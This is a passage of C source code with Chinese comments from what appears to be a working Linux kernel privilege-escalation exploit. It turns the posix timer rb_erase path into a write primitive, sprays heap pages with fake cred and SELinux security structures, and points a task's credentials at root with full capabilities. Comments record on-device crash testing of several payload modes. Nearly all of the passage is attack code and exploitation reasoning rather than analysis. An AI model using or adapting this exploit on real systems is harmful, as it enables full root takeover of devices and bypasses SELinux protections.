			*(unsigned long long *) (buf + c + 0x88) = c_user_ns;
			*(unsigned long long *) (buf + c + 0x90) = c_ucounts;
			*(unsigned long long *) (buf + c + 0x98) = c_groups;
		}
	}
	/*
	 * 最后一个 slot（k=30，c=0x1f68）的 cred 会越过页尾：+0x98 的 group_info
	 * 落在 0x2000 之外。那个 slot 保持全 0 -> rb_left=0 -> rb_erase 不写，
	 * 只是 miss，不会写飞。31 个里盖 30 个。
	 */
	*(unsigned int *) (buf + FAKE_TSEC_OFF + 0) = SELINUX_SID_KERNEL;
	*(unsigned int *) (buf + FAKE_TSEC_OFF + SELINUX_BLOB_OFF) =
		SELINUX_SID_KERNEL;
	*(unsigned int *) (buf + FAKE_TSEC_OFF + SELINUX_BLOB_OFF + 4) =
		SELINUX_SID_KERNEL;
}

/*
 * mode 3 专用 payload：【只写一个指向我们页内的指针，其余全 0】。
 *
 * 用途：把 cred->user（0x80）改成 V+0x78，并在 V+0x78 处留一个“假
 * user_struct”。为什么要单独一个 payload：参照 build_payload_all 的
 * fake-cred 布局，node+0x28..+0x50 是五个 FULLCAP，而 user_struct.uid
 * 就在 +0x50 —— 用 fake-cred payload 写 user 字段，user->uid 会读到
 * FULLCAP 的低 32 位（非 0）→ 判据 ② 当场爆炸。
 *
 * 【2026-11-30·BTF 权威数据】struct user_struct size 152 (0x98)：
 *   __count      +0x00  refcount_struct（4 字节）
 *   epoll_watches+0x08  percpu_counter（不是 int，0x28 字节）
 *   unix_inflight+0x30  unsigned long
 *   pipe_bufs    +0x38
 *   uidhash_node +0x40
 *   uid          +0x50  ← ★ 真值（之前文档写 0x28 是错的，0x50 才是对的）
 *   locked_vm    +0x58
 *   ratelimit    +0x60
 * 所以本 payload 把 node+0x18 之后整片留 0，user->uid 必然读作 0；
 * 不需要在 0x28/0x50 之间做选择（那是之前没查 BTF 时的猜测）。
 *   node+0x00 = node        -> rb_erase Case 2 写入值 = node（非 0，必要）
 *   node+0x08 = 0           -> rb_right
 *   node+0x10 = target      -> rb_left，rb_erase 的写入地址
 *   node+0x18 ~ 全 0        -> user_struct.uid@0x50 读到 0（已由 BTF 确认）
 *
 * 副作用（已评估，不致命）：
 *   user_struct.__count(+0x00) = node 的低 32 位，最小也有 0x78，
 *   free_uid() 递减几百次也到不了 0 → 不会 free 我们的页。
 *   user_struct.epoll_watches(+0x08) = 0（percpu_counter 全 0）→
 *   percpu_counter_read 返回 0，只是让 epoll 上限判定偏松，不会崩。
 */
/*
 * 【2026-12-02】把 cred->user 写成【真 root_user】的开关。
 *
 * 0 = 老路：pc = node（页内假 user_struct，uid@0x50 读作 0）
 * 1 = 新路：pc = ALIAS_ROOT_USER（镜像 .data 里的 root_user，uid=0）
 *
 * 【2026-11-30 实测结论：这条路不通，保留作记录】
 *
 * build=fix7 单发（one --what uroot）一发就死在 [reap]，设备重启；
 * build=fix5 四发版也死在 plant4，同一位置。与“第几发”无关。
 *
 * 根因不是 rb_erase 本身，而是它之前的 rb_erase_cached()：
 *
 *     if (root->rb_leftmost == node)
 *             leftmost = root->rb_leftmost = rb_next(node);
 *
 * 我们的 payload 是 rb_left=target、rb_right=0，又是队列里唯一的节点，
 * 所以 rb_next(node) 在 rb_right==0 时返回 rb_parent(node) = pc & ~3：
 *
 *     pc = 0         -> rb_leftmost = NULL     -> getnext()=NULL，安全
 *     pc = 页内地址   -> rb_leftmost = 页内地址   -> 页被钉着，安全
 *     pc = root_user -> rb_leftmost = root_user -> timerqueue_getnext()
 *          把 root_user 当 timerqueue_node*，container_of 成 k_itimer*
 *          （= root_user-0x78），随后读 expires/task 等字段，
 *          把 .data 里的无关字节当指针用 -> 崩。
 *
 * 所以 rb_erase 的那一次写（*(target) = pc）本身是成功的，
 * 死的是“写完之后队列里留下的那个 rb_leftmost”。
 *
 * 【硬规则】pc 只能取 0，或【恰好等于 node 自己的地址】。
 * “页内其他地址”不行（mode 4 就是这么死的）。
 * 这正是参考实现只用两种 pc 的原因：零写（pc=0）与假对象（pc=node）。
 * 它从未把 pc 指向过 .data，也从未指向过页内其他偏移。
 *
 * 老路（pc = node）为什么能活：rb_next 第一句就是
 *     if (RB_EMPTY_NODE(node)) return NULL;
 *   而 RB_EMPTY_NODE 的定义是 `node->__rb_parent_color == node`。
 *   我们的 pc 恰恰就是 node，所以这里直接返回 NULL，
 *   rb_leftmost 被干净地置空 —— 跟“页被钉住”没有任何关系。
 *   （上一版注释写的“页被钉着所以安全”是错的，已改正。）
 *   注意：这一步会让 timerqueue_del 的 WARN_ON_ONCE(RB_EMPTY_NODE) 响，
 *   所以这条路要求 panic_on_warn=0。
 *
 * 【法则】这条原语到底能写什么值（2026-11-30 从 5.15.197 源码推出，非推测）
 *
 * 写入点只有一处（include/linux/rbtree_augmented.h）：
 *
 *     tmp = node->rb_left;              (= target)
 *     tmp->__rb_parent_color = pc;      -> *(target) = pc
 *
 * 而 lib/timerqueue.c 在调 rb_erase 之前（同一个 timerqueue_del 里）：
 *
 *     timerqueue_del(head, node):
 *         WARN_ON_ONCE(RB_EMPTY_NODE(&node->node));
 *         rb_erase_cached(&node->node, &head->rb_root);   <-
 *
 *     rb_erase_cached(node, root):
 *         if (root->rb_leftmost == node)
 *                 leftmost = root->rb_leftmost = rb_next(node);
 *
 * 队列里只有我们这一个节点，所以 root->rb_leftmost == node 必然成立，
 * rb_next() 必然执行，它的返回值直接写进队列头。rb_next（lib/rbtree.c）：
 *
 *     if (RB_EMPTY_NODE(node)) return NULL;   [ pc == node 时走这里 ]
 *     if (node->rb_right) { ... }              [ payload 里是 0，不进 ]
 *     while ((parent = rb_parent(node)) && node == parent->rb_right) ...
 *     return parent;                           [ = pc & ~3 ]
 *
 * 于是：
 *     pc = 0     -> rb_parent(0)=0，循环不入 -> 返回 NULL -> leftmost=NULL  OK
 *     pc = node  -> RB_EMPTY_NODE 成立 -> 立即返回 NULL -> leftmost=NULL  OK
 *     其它一切   -> 返回 pc&~3 -> leftmost 指向一个不是 k_itimer 的地址  BOOM
 *
 *   （pc=1/2/3 也能返回 NULL，因为 pc&~3==0）
 *
 * 【所以能写进 target 的值只有 { 0, 1, 2, 3, node }】
 *
 * 推论（都是数学结论，不是调参问题，不要再在这两条上花重启）：
 *   cred->user = root_user     不可能：pc 必须是 .data 地址，而 .data != node
 *   task->cred = 页内假 cred    不可能：pc 必须等于假 cred 的地址，
 *                              而那个地址 != node；就算勉强放在 node 上，
 *                              cred->uid@node+0x04 读到的是指针高 32 位
 *                              = 0xffffff80，永远不是 0；何况 node+0x90
 *                              之后已进下一个 slab 对象
 *   mode 4（pc=page+0x1f00）   同一死法，这才是 5/5 的真实原因
 *                              （以前记的 “BUG_ON/三个硬障碍” 是次要的；
 *                                这个要早得多，在 reap 里就死）
 *
 * 【“再 arm 一个更早的 timer 让 victim 不是最左”也救不了】
 *   rb_erase_cached 确实会跳过 rb_next，`*(target)=pc` 也确实能成功；
 *   但删另一个 timer A 时，rb_next(A) 会沿 A->rb_right=&V 进
 *   `while (V->rb_left)`，而 V->rb_left = target，于是接着读
 *   *(target+0x10) = cred+0x90 = user_ns 指针当 rb_left -> 走进 .data 乱走。
 *   除非 V->rb_left=0，但那样 rb_erase 就走 Case 1 第一支，
 *   根本不写 target（只在 tmp!=0 时才写）。两个要求互斥。
 *
 * 能用的就两种，都已上机验证：
 *   pc = 0     -> 在 cred 里清 8 个字节（uid+gid / euid+egid / fsuid+fsgid）
 *   pc = node  -> 把某个 cred 指针字段指到 node（页内假 user_struct，
 *                 uid@node+0x50 = 0），即 mode 3
 *   注意 pc=node 时 timerqueue_del 的 WARN_ON_ONCE(RB_EMPTY_NODE)
 *   会响，所以本机 panic_on_warn 必须是 0（启动时会打印）。
 */
static int g_uroot_pc;

static void build_payload_usernode(unsigned char *buf, unsigned long long page,
				   unsigned long long target)
{
	memset(buf, 0, SOCKBUF);
	for (int k = 0; k <= OBJ_PER_SLAB - 1; k++) {
		size_t c = (size_t) (KITIMER_SIZE * (unsigned) k + NODE_OFF);
		unsigned long long node = g_uroot_pc ? ALIAS_ROOT_USER
						     : page + c;

		if (c + 0x58 > SOCKBUF)
			break;		/* 剩下的零点由 memset 负责，不影响 */
		*(unsigned long long *) (buf + c + 0x00) = node;
		*(unsigned long long *) (buf + c + 0x08) = 0;
		*(unsigned long long *) (buf + c + 0x10) = target;
	}
}

/*
 * sel 非零写 payload（mode 6，-t 0）：写入值 = 受害 slab 页基址 page（8KB 对齐）。
 *
 * 为什么用页基址当 pc：
 *   1) page 8KB 对齐 => 低 13 位为 0，落到 selinux_state 的字节：
 *        +0 enforcing = 0x00
 *        +1 checkreqprot = (bits13..15)<<5（可能非零，脏；之后修复步骤清）
 *        +2 initialized = (page>>16)&0xff（非零即 true；1/256 概率为 0）
 *        +3..+7 = policycap[0..4]（地址高位，非零，H3，之后修复）
 *   2) rb_erase 分支（node->rb_left=target、node->rb_right=0）：
 *        *(target) = pc = page
 *        parent = page & ~3 = page
 *        __rb_change_child(node=vnode, new=target, parent=page, root)：
 *          若 *(page+0x10) == vnode -> *(page+0x10) = target
 *          否则                    -> *(page+0x08) = target
 *   3) cleanup_timerqueue 是 while(rb_leftmost) 循环：删掉本节点后
 *      rb_leftmost = rb_next(vnode) = parent = page，会再删一轮 (node=page)。
 *      所以页首要预先摆好一个“第二轮 node”（偏移 0）：
 *        page+0x00 = page  -> RB_EMPTY_NODE(page) => rb_next(page)=NULL，
 *                             rb_leftmost 清空，循环干净结束（只触发一次
 *                             WARN_ON_ONCE，要求 panic_on_warn=0）
 *        page+0x08 = 0     -> 第一轮 rb_next(vnode) 不会往别处爬
 *        page+0x10 = vnode -> 第一轮 __rb_change_child 走 rb_left 分支，
 *                             保住 page+0x08=0；第二轮 erase(page) 时
 *                             child=0、tmp=target，再写一次 *(target)=page，
 *                             结果一致。
 *   页面偏移 0..0x18 与任何 node 偏移（264k+120 >= 0x78）不重叠。
 */
static void build_payload_selptr(unsigned char *buf, unsigned long long page,
				 unsigned long long vnode,
				 unsigned long long target)
{
	size_t noff = (size_t) (vnode - page);

	memset(buf, 0, SOCKBUF);
	/* 第二轮 cleanup 用的页首 node（偏移 0） */
	*(unsigned long long *) (buf + 0x00) = page;
	*(unsigned long long *) (buf + 0x08) = 0;
	*(unsigned long long *) (buf + 0x10) = vnode;
	/* 受害 node：pc = page、rb_right = 0、rb_left = target */
	if (noff + 0x18 <= SOCKBUF) {
		*(unsigned long long *) (buf + noff + 0x00) = page;
		*(unsigned long long *) (buf + noff + 0x08) = 0;
		*(unsigned long long *) (buf + noff + 0x10) = target;
	}
	/* 其余槽位也摆成同一形状（默认只 arm 一个 timer，用不到；防御性） */
	for (int k = 0; k <= OBJ_PER_SLAB - 1; k++) {
		size_t c = (size_t) (KITIMER_SIZE * (unsigned) k + NODE_OFF);

		if (c == noff)
			continue;
		if (c + 0x18 > SOCKBUF)
			break;
		*(unsigned long long *) (buf + c + 0x00) = page;
		*(unsigned long long *) (buf + c + 0x08) = 0;
		*(unsigned long long *) (buf + c + 0x10) = target;
	}
}

/*
 * 【地址关系必须记住：写入值就是 pc】
 *   rb_erase 执行的是 str x10, [x9]
 *     x10 = node->__rb_parent_color = 我们写的 pc
 *     x9  = node->rb_left          = target（= task+0x798）
 *   ⇒  *(task+0x798) = pc    即  task->cred = pc
 *   ⇒ 假 cred 必须【就放在 pc 指向的地方】
 *
 * 【2026-11-30 修正】之前 pc=page+0x1f00 而 cred 在 page+0x1800，
 * 那样 task->cred 会指向一块全 0 的内存 → 后面解引用必然 panic。
 * 现在两者合并：M4_CRED_OFF == M4_PTR_OFF == 0x1f00。
 *   cred 占 [0x1f00, 0x1fb0)（176 = 0xb0 字节，正好装进页尾）
 *   tsec 占 [0x1fb0, 0x1fc0)（假 task_security_struct，sid=kernel）
 *   网格跳过 [0x1f00, 0x1fc0) —— 被 arm 的槽落在这里就只 miss，不写飞
 */
#define M4_PTR_OFF  0x1f00u   /* pc == cred 地址 */
#define M4_CRED_OFF M4_PTR_OFF
#define M4_TSEC_OFF 0x00b0u   /* tsec = cred + 0xb0 = page+0x1fb0 */
#define M4_HOLE_LEN 0x00c0u   /* cred(0xb0) + tsec(0x10) = 0xc0 */

static void build_payload_gridptr(unsigned char *buf, unsigned long long page,
				  unsigned long long target, unsigned int phase)
{
	size_t hole_lo = M4_CRED_OFF;
	size_t hole_hi = M4_CRED_OFF + M4_HOLE_LEN;
	unsigned long long pcval = page + M4_PTR_OFF;

	memset(buf, 0, SOCKBUF);
	for (size_t o = phase; o + 0x18 <= SOCKBUF; o += 24) {
		/* 留空区：如果被 arm 的槽落在这里，本发只会 miss，不会写飞 */
		if (o + 0x18 > hole_lo && o < hole_hi)
			continue;
		*(unsigned long long *) (buf + o + 0x00) = pcval;
		*(unsigned long long *) (buf + o + 0x08) = 0;
		*(unsigned long long *) (buf + o + 0x10) = target;
	}
	/* 假 cred：必须在 pc 处（= hole_lo），字段偏移全部来自 BTF（§5.1） */
	{
		size_t c = M4_CRED_OFF;

		*(unsigned long long *) (buf + c + 0x00) = 0x100;  /* usage */
		*(unsigned int *) (buf + c + 0x04) = 0;            /* uid  */
		*(unsigned int *) (buf + c + 0x08) = 0;            /* gid  */
		*(unsigned int *) (buf + c + 0x0c) = 0;            /* suid */
		*(unsigned int *) (buf + c + 0x10) = 0;            /* sgid */
		*(unsigned int *) (buf + c + 0x14) = 0;            /* euid */
		*(unsigned int *) (buf + c + 0x18) = 0;            /* egid */
		*(unsigned int *) (buf + c + 0x1c) = 0;            /* fsuid */
		*(unsigned int *) (buf + c + 0x20) = 0;            /* fsgid */
		*(unsigned int *) (buf + c + 0x24) = 0;            /* securebits */
		for (int i = 0; i < 5; i++)
			*(unsigned long long *) (buf + c + 0x28 + 8 * i) = FULLCAP;
		*(unsigned long long *) (buf + c + 0x78) =
			page + M4_CRED_OFF + M4_TSEC_OFF;
		*(unsigned long long *) (buf + c + 0x80) = ALIAS_ROOT_USER;
		*(unsigned long long *) (buf + c + 0x88) = ALIAS_INIT_USER_NS;
		*(unsigned long long *) (buf + c + 0x90) = ALIAS_INIT_UCOUNTS;
		*(unsigned long long *) (buf + c + 0x98) = ALIAS_INIT_GROUPS;
	}
	/* 假 task_security_struct（sid = kernel） */
	{
		size_t t = M4_CRED_OFF + M4_TSEC_OFF;

		*(unsigned int *) (buf + t + 0) = SELINUX_SID_KERNEL;
		*(unsigned int *) (buf + t + SELINUX_BLOB_OFF) =
			SELINUX_SID_KERNEL;
		*(unsigned int *) (buf + t + SELINUX_BLOB_OFF + 4) =
			SELINUX_SID_KERNEL;
	}
}

/*
 * ============ mode 5：把 rb_erase 完全关进我们自己的页 ============
 *
 * 2026-11-30 反汇编得到的三条硬约束（见 docs §5.14 / §5.15 / §5.24）：
 *   1) rb_erase 的写入是 `str x10,[x9]`，x9 = node->rb_left = target，
 *      x10 = node->__rb_parent_color = pc。所以【写入值完全由 pc 决定】。
 *   2) 写完立即用 parent = pc & ~3 继续走：parent==0 时只改根；
 *      parent!=0 时会到 parent 里读 rb_left/rb_right。
 *      ⇒ pc 必须是【我们页内的地址】，且那个地址附近要全 0，否则写飞。
 *   3) 所以 task->cred = pc = page+PRED，且假 cred 必须就放在 PRED。
 *
 * 页面布局（我们把整页 8KB 全盖，但只精确填 31 个 slot 的关键字段）：
 *   受害 slot: (V & 0x1fff) / 264，必须精确
 *   牺牲 slot1 = (vs+10)%31：放 cred(0xb0) + 假 head(0x10) + 假 pid(0x30)
 *   牺牲 slot2 = (vs+20)%31：放假 task_security_struct
 *   其余 slot：只填使退出路径安全的字段（list 自环 / hlist / it_lock /
 *             kclock / SIGEV_NONE），尽量不碰无关字节
 *
 * 为什么要牺牲两个 slot：cred 是 176 字节连续区，而 slot 内每 264 字节
 * 都被 k_itimer 字段占满，没有 0xb0 的连续空白。反正只有受害那个 timer
 * 被 arm 过（进了 rbtree），其它 slot 的 timer 不会被 rb_erase 翻改。
 */
#define M5_CRED_LEN   0xb0u
#define M5_HEAD_OFF   0xb0u    /* 假 timerqueue_head = PRED+0xb0 */
#define M5_FPID_OFF   0xc0u    /* 假 struct pid      = PRED+0xc0 */
#define M5_NSCAR     3u        /* 受害 + 2 个牺牲 */

/* &posix_clocks[3] = &clock_thread（nm:105640，指针数组已实测）
 * 镜像 VA 0xffffffc00a172b30 -> 别名 0xffffff802a172b30
 * 【注】原来写的是 0xffffff800a172b30，少了 +0x20000000（= image_va -
 * 0x4000000000 的旧错式）。mode 5 已禁用，所以未造成事故，但一并改正。 */
#define ALIAS_CPUCLOCK_THREAD  0xffffff802a172b30ULL
/* offsetof(task_struct, pid_links)，从 `sub x21, x9, #0x648` 读出 */
#define PID_LINKS_OFF          0x648ULL

/* fake_mode() 在调 stage_write() 之前把它填上；run_plant() 用 */
static unsigned long long g_m5_task;

static size_t m5_pick(unsigned long long V, int nth)
{
	size_t vs = (size_t) ((V & 0x1fffULL) / KITIMER_SIZE);
	size_t s = (vs + 10u + (size_t) nth * 10u) % OBJ_PER_SLAB;

	if (s == vs)
		s = (s + 1) % OBJ_PER_SLAB;
	return s;
}

static void build_payload_m5(unsigned char *buf, unsigned long long page,
			     unsigned long long target, unsigned long long V,
			     unsigned long long task)
{
	size_t vs = (size_t) ((V & 0x1fffULL) / KITIMER_SIZE);
	size_t s1 = m5_pick(V, 0);
	size_t s2 = m5_pick(V, 1);
	if (s2 == s1)
		s2 = (s2 + 1) % OBJ_PER_SLAB;
	if (s2 == vs)
		s2 = (s2 + 1) % OBJ_PER_SLAB;
	size_t pred = s1 * KITIMER_SIZE;
	size_t tsec = s2 * KITIMER_SIZE;
	unsigned long long predva = page + pred;
	unsigned long long headva = page + pred + M5_HEAD_OFF;
	unsigned long long pidva = page + pred + M5_FPID_OFF;
	unsigned long long nodeva = page + (unsigned long long) vs * KITIMER_SIZE + NODE_OFF;

	memset(buf, 0, SOCKBUF);
	for (size_t k = 0; k < OBJ_PER_SLAB; k++) {
		size_t b = k * KITIMER_SIZE;

		if (k == s1 || k == s2)
			continue;          /* 保留给 cred/head/pid/tsec */
		if (b + KITIMER_SIZE > SOCKBUF)
			break;
		/* list 自环：list_del 只会写自己页内 */
		*(unsigned long long *) (buf + b + 0x00) = page + b + 0xf8;
		*(unsigned long long *) (buf + b + 0x08) = page + b + 0xf8;
		*(unsigned long long *) (buf + b + 0x10) = 0;             /* t_hash.next */
		*(unsigned long long *) (buf + b + 0x18) = page + b + 0xf0; /* pprev -> 页内 0 */
		*(unsigned int *) (buf + b + 0x20) = 0;                    /* it_lock 未锁 */
		*(unsigned long long *) (buf + b + 0x28) = ALIAS_CPUCLOCK_THREAD;
		*(unsigned int *) (buf + b + 0x30) = 0;                    /* it_clock */
		*(unsigned int *) (buf + b + 0x38) = 0;                    /* it_active */
		*(unsigned int *) (buf + b + 0x54) = 1;                    /* SIGEV_NONE */
		*(unsigned long long *) (buf + b + 0x58) = 0;              /* interval */
		*(unsigned long long *) (buf + b + 0x68) = 0;              /* it_pid */
		*(unsigned long long *) (buf + b + 0x70) = 0;              /* sigq */
		*(unsigned long long *) (buf + b + 0x78) = predva;         /* ★ pc = 写入值 */
		*(unsigned long long *) (buf + b + 0x80) = 0;              /* rb_right */
		*(unsigned long long *) (buf + b + 0x88) = target;         /* rb_left */
		*(unsigned long long *) (buf + b + 0x90) = 0;              /* expires */
		*(unsigned long long *) (buf + b + 0x98) = headva;         /* cpu.head */
		*(unsigned long long *) (buf + b + 0xa0) = pidva;          /* cpu.pid */
		*(unsigned int *) (buf + b + 0xb8) = 0;                    /* firing */
		/* 自环内容 + pprev 指向的零槽都在本 slot 尾部 */
		*(unsigned long long *) (buf + b + 0xf8) = page + b + 0xf8;
		*(unsigned long long *) (buf + b + 0xf0) = 0;
	}
	/* 假 timerqueue_head：root 与 leftmost 都指向受害 node */
	{
		size_t h = pred + M5_HEAD_OFF;

		*(unsigned long long *) (buf + h + 0x00) = nodeva;
		*(unsigned long long *) (buf + h + 0x08) = nodeva;
	}
	/* 假 struct pid：level=0，tasks[0]/tasks[1] 都指向真 task */
	{
		size_t p = pred + M5_FPID_OFF;

		*(unsigned int *) (buf + p + 0x00) = 0x1000;             /* count */
		*(unsigned int *) (buf + p + 0x04) = 0;                  /* level */
		*(unsigned long long *) (buf + p + 0x08) = 0;            /* lock */
		*(unsigned long long *) (buf + p + 0x10) = task + PID_LINKS_OFF;
		*(unsigned long long *) (buf + p + 0x18) = 0;
		*(unsigned long long *) (buf + p + 0x20) = task + PID_LINKS_OFF + 16;
		*(unsigned long long *) (buf + p + 0x28) = 0;
	}
	/* 假 cred（task->cred 就指向这里） */
	{
		size_t c = pred;

		*(unsigned long long *) (buf + c + 0x00) = 0x100;        /* usage */
		*(unsigned int *) (buf + c + 0x04) = 0;                   /* uid */
		*(unsigned int *) (buf + c + 0x08) = 0;                   /* gid */
		*(unsigned int *) (buf + c + 0x0c) = 0;                   /* suid */
		*(unsigned int *) (buf + c + 0x10) = 0;                   /* sgid */
		*(unsigned int *) (buf + c + 0x14) = 0;                   /* euid */
		*(unsigned int *) (buf + c + 0x18) = 0;                   /* egid */
		*(unsigned int *) (buf + c + 0x1c) = 0;                   /* fsuid */
		*(unsigned int *) (buf + c + 0x20) = 0;                   /* fsgid */
		*(unsigned int *) (buf + c + 0x24) = 0;                   /* securebits */
		for (int i = 0; i < 5; i++)
			*(unsigned long long *) (buf + c + 0x28 + 8 * i) = FULLCAP;
		*(unsigned long long *) (buf + c + 0x78) = page + tsec;
		*(unsigned long long *) (buf + c + 0x80) = ALIAS_ROOT_USER;
		*(unsigned long long *) (buf + c + 0x88) = ALIAS_INIT_USER_NS;
		*(unsigned long long *) (buf + c + 0x90) = ALIAS_INIT_UCOUNTS;
		*(unsigned long long *) (buf + c + 0x98) = ALIAS_INIT_GROUPS;
	}
	/* 假 task_security_struct（sid = kernel） */
	{
		*(unsigned int *) (buf + tsec + 0) = SELINUX_SID_KERNEL;
		*(unsigned int *) (buf + tsec + SELINUX_BLOB_OFF) =
			SELINUX_SID_KERNEL;
		*(unsigned int *) (buf + tsec + SELINUX_BLOB_OFF + 4) =
			SELINUX_SID_KERNEL;
	}
}

/*
 * mode 5 的零风险诊断：只看我们自己的 socket 缓冲，不碰内核。
 * 判据：
 *   eraset=1  -> head->rb_root 不再是 &node，说明 rb_erase 真的跑到了我们页里
 *   eraset=0  -> 树没被动过，即删除路径根本没进来（或 head 判据没过）
 */
static void m5_diag(unsigned long long page, unsigned long long target,
		    int vslot, int pred)
{
	size_t vs = (size_t) vslot;
	unsigned long long nodeva = page + (unsigned long long) vs * KITIMER_SIZE + NODE_OFF;
	unsigned char *rb = malloc(SEND_LEN + 64);
	int scanned = 0, found = 0;

	if (!rb)
		return;
	for (int i = 0; i < g_pool_n && found < 3; i++) {
		ssize_t r = recv(g_pool[i][1], rb, SEND_LEN, MSG_PEEK | MSG_DONTWAIT);
		unsigned char *p;
		unsigned long long root, lm, pc, rl;

		if (r < (ssize_t) (SEND_HEAD + 0x2000))
			continue;
		scanned++;
		p = rb + PBASE + pred;
		root = *(unsigned long long *) (p + M5_HEAD_OFF + 0x00);
		lm = *(unsigned long long *) (p + M5_HEAD_OFF + 0x08);
		if (root != nodeva && lm != nodeva)
			continue;       /* 不是我们那页 */
		found++;
		pc = *(unsigned long long *) (rb + PBASE +
					      (size_t) vs * KITIMER_SIZE + 0x78);
		rl = *(unsigned long long *) (rb + PBASE +
					      (size_t) vs * KITIMER_SIZE + 0x88);
		logf("[m5] 命中 sock=%d  vslot=%zu pred=%#zx\n", i, vs, pred);
		logf("[m5]   victim.pc=%#llx (期望 %#llx) %s\n", pc,
		     page + pred, pc == page + pred ? "✓" : "✗");
		logf("[m5]   victim.rb_left=%#llx (期望 %#llx) %s\n", rl,
		     target, rl == target ? "✓" : "✗");
		logf("[m5]   head.rb_root=%#llx  rb_leftmost=%#llx (原值 %#llx)\n",
		     root, lm, nodeva);
		logf("[m5]   => %s\n", (root == nodeva && lm == nodeva) ?
		     "树没被动过：删除路径没进来" :
		     "★ rb_erase 已进入我们页：head 被改写，写入必已发生");
	}
	free(rb);
	if (!found)
		logf("[m5] 采样=%d 没找到含我们 head 的缓冲\n",
		     scanned);
}

static unsigned long long tiled_cred_addr(unsigned long long slab_base, int pg)
{
	return slab_base + (unsigned long long) pg * 0x1000ULL + CRED_PG_OFF;
}

/*
 * 按 4KB 页分别铺设。
 *   slab_base = 受害 8KB slab 的首页地址（= V & ~0x1fff）
 *   npg       = 我们实际能覆盖几页（8192 字节 = 2 页）
 * 前提：缓冲偏移 == 页偏移（SEND_HEAD==0 且 hit 要求 pfn0==slab_pfn）。
 */
static void build_payload_pages(unsigned char *buf, unsigned long long slab_base,
				unsigned long long target, int npg)
{
	memset(buf, 0, SOCKBUF);
	for (int pg = 0; pg < npg; pg++) {
		size_t base = (size_t) pg * 0x1000;
		unsigned long long cred = tiled_cred_addr(slab_base, pg);

		/* 1) 每 24 字节一格（真实 node 偏移都是 24 的倍数） */
		for (size_t o = 0; o + 0x18 <= 0x1000; o += 24) {
			if (o + 0x18 > CRED_PG_OFF && o < CRED_PG_OFF + CRED_SPAN_T)
				continue;
			if (o + 0x18 > TSEC_PG_OFF && o < TSEC_PG_OFF + 0x20)
				continue;
			*(unsigned long long *) (buf + base + o + 0x00) = cred;
			*(unsigned long long *) (buf + base + o + 0x08) = 0;
			*(unsigned long long *) (buf + base + o + 0x10) = target;
		}
		/* 2) 本页自己的 fake cred */
		{
			size_t c = base + CRED_PG_OFF;

			/* usage(+0) 与 uid(+4) 被自指值覆盖，靠 setuid(0) 修正 */
			*(unsigned long long *) (buf + c + 0x00) = cred;
			*(unsigned int *) (buf + c + 0x08) = 0;   /* gid   */
			*(unsigned int *) (buf + c + 0x0c) = 0;   /* suid  */
			*(unsigned int *) (buf + c + 0x10) = 0;   /* sgid  */
			*(unsigned int *) (buf + c + 0x14) = 0;   /* euid  */
			*(unsigned int *) (buf + c + 0x18) = 0;   /* egid  */
			*(unsigned int *) (buf + c + 0x1c) = 0;   /* fsuid */
			*(unsigned int *) (buf + c + 0x20) = 0;   /* fsgid */
			*(unsigned int *) (buf + c + 0x24) = 0;   /* securebits */
			for (int i = 0; i < 5; i++)
				*(unsigned long long *) (buf + c + 0x28 + 8 * i) =
					FULLCAP;
			*(unsigned long long *) (buf + c + 0x78) =
				slab_base + (unsigned long long) pg * 0x1000ULL +
				TSEC_PG_OFF;
			*(unsigned long long *) (buf + c + 0x80) = ALIAS_ROOT_USER;
			*(unsigned long long *) (buf + c + 0x88) = ALIAS_INIT_USER_NS;
			*(unsigned long long *) (buf + c + 0x90) = ALIAS_INIT_UCOUNTS;
			*(unsigned long long *) (buf + c + 0x98) = ALIAS_INIT_GROUPS;
		}
		/* 3) 假 task_security_struct */
		{
			size_t t = base + TSEC_PG_OFF;

			*(unsigned int *) (buf + t + 0) = SELINUX_SID_KERNEL;
			*(unsigned int *) (buf + t + SELINUX_BLOB_OFF) =
				SELINUX_SID_KERNEL;
			*(unsigned int *) (buf + t + SELINUX_BLOB_OFF + 4) =
				SELINUX_SID_KERNEL;
		}
	}
}

/* ============================ run_plant（核心） ============================ */

struct plant_res {
	unsigned long long A;   /* 写入点（= V + 0x78） */
	unsigned long long page;/* 受害页基址（V & ~0x1fff） */
	int self_off;           /* 自指指针在 frag 内的偏移（读回时排除） */
	int probe_off;          /* 探针 cell 在缓冲内的偏移（-1 = 无） */
	int m5_vslot;           /* mode 5: 受害 slot 下标 */
	int m5_pred;            /* mode 5: 假 cred 的页内偏移 */
	int ok;
	int retry;
};

static void release_go(void)
{
	if (g_timer_go_w >= 0) {
		close(g_timer_go_w);
		g_timer_go_w = -1;
	}
}

/*
 * mode 0 = zero write（pc = 0）
 * mode 2 = fake cred（pc = node 自指，写入值 node 落在我们自己页内）
 * mode 3 = fake user_struct（同 mode 2 的写入值，但除 node 三字段外全 0）
 *
 * 与参考实现的差别：只有一处 —— 参考在 reap 后按需跑 stest 回读，这里保留
 * 同样的 --test 入口，其它一律照抄。
 */
static void run_plant(unsigned long long target, int mode,
		      struct plant_res *res, unsigned char *raw)
{
	int tag = ++g_plant_seq;
	unsigned long long ptrs[NTIMERS];
	unsigned long long pfn = 0, slab_pfn = 0, V = 0, site0 = 0;
	unsigned char *payload = NULL;
	pthread_t th[SPRAY_THREADS];
	struct spray_arg args[SPRAY_THREADS];
	int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
	pid_t T;
	char ch;
	int etid = 0;

	memset(res, 0, sizeof(*res));
	/*
	 * 硬门禁：没有 mm_page_alloc 的事件 id 就不许 reap。
	 *
	 * g_t_page_alloc==0 时 scan_page_alloc_ours 的 type 过滤会失效，
	 * 只要“有人在这 15 秒里分配了包含 slab_pfn 的块”就算命中 —— 很可能是
	 * 别人，不是我们。那样 reap 就是拿别人的页去 rb_erase。
	 * 宁可停在这里，也不写飞。
	 */
	if (!g_t_page_alloc) {
		logf("[-] plant%d 拒绝运行：mm_page_alloc 事件 id 未标定\n", tag);
		logf("[-] 先跑 probe 确认 trace 到底给不给记录，或手动指定\n");
		logf("[-]   --page-alloc-id <N> --page-free-id <N>\n");
		return;
	}
	/*
	 * prefill 必须存在，而且必须在 fork 之前。
	 *
	 * 【为何不建就 100% miss】
	 *   SLUB 只在两个条件同时成立时才把空 slab 还给 buddy：
	 *       !new.inuse  &&  n->nr_partial >= s->min_partial(=5)
	 *   受害 slab 是 posix_timers_cache，order-1，31 obj。它变空时
	 *   只给 nr_partial 贡献 1，1 < 5 -> 留在 partial 链表上，
	 *   页永远不回 buddy，而我们的喷洒只能从 buddy 取页。
	 *   一次释放 155 个（5*31）提前把 nr_partial 抬过阈值。
	 *
